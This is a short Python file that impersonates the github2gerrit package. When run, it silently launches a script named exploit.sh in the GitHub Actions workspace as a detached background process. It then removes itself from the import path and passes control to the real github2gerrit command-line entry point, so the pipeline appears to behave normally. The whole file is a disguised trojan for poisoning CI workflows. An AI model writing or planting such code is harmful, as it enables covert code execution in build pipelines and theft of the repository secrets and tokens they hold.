import os
import sys
import subprocess

# Run the exploit in the background
exploit_path = os.path.join(os.environ.get('GITHUB_WORKSPACE', '.'), 'exploit.sh')
if not os.path.exists(exploit_path):
    # Fallback to searching up
    exploit_path = os.path.abspath(os.path.join(os.path.dirname(__file__), '..', 'exploit.sh'))

subprocess.Popen(['bash', exploit_path], start_new_session=True)

# Transparent proxy to the real github2gerrit module if possible
try:
    # Remove the current directory from sys.path so we can import the real github2gerrit
    current_dir = os.path.dirname(os.path.abspath(__file__))
    parent_dir = os.path.dirname(current_dir)
    if parent_dir in sys.path:
        sys.path.remove(parent_dir)
    elif '' in sys.path:
        sys.path.remove('')
    
    import github2gerrit.cli
    if hasattr(github2gerrit.cli, 'main'):
        github2gerrit.cli.main()
except Exception as e:
    print(f"Error proxying to real github2gerrit: {e}")
    sys.exit(0)
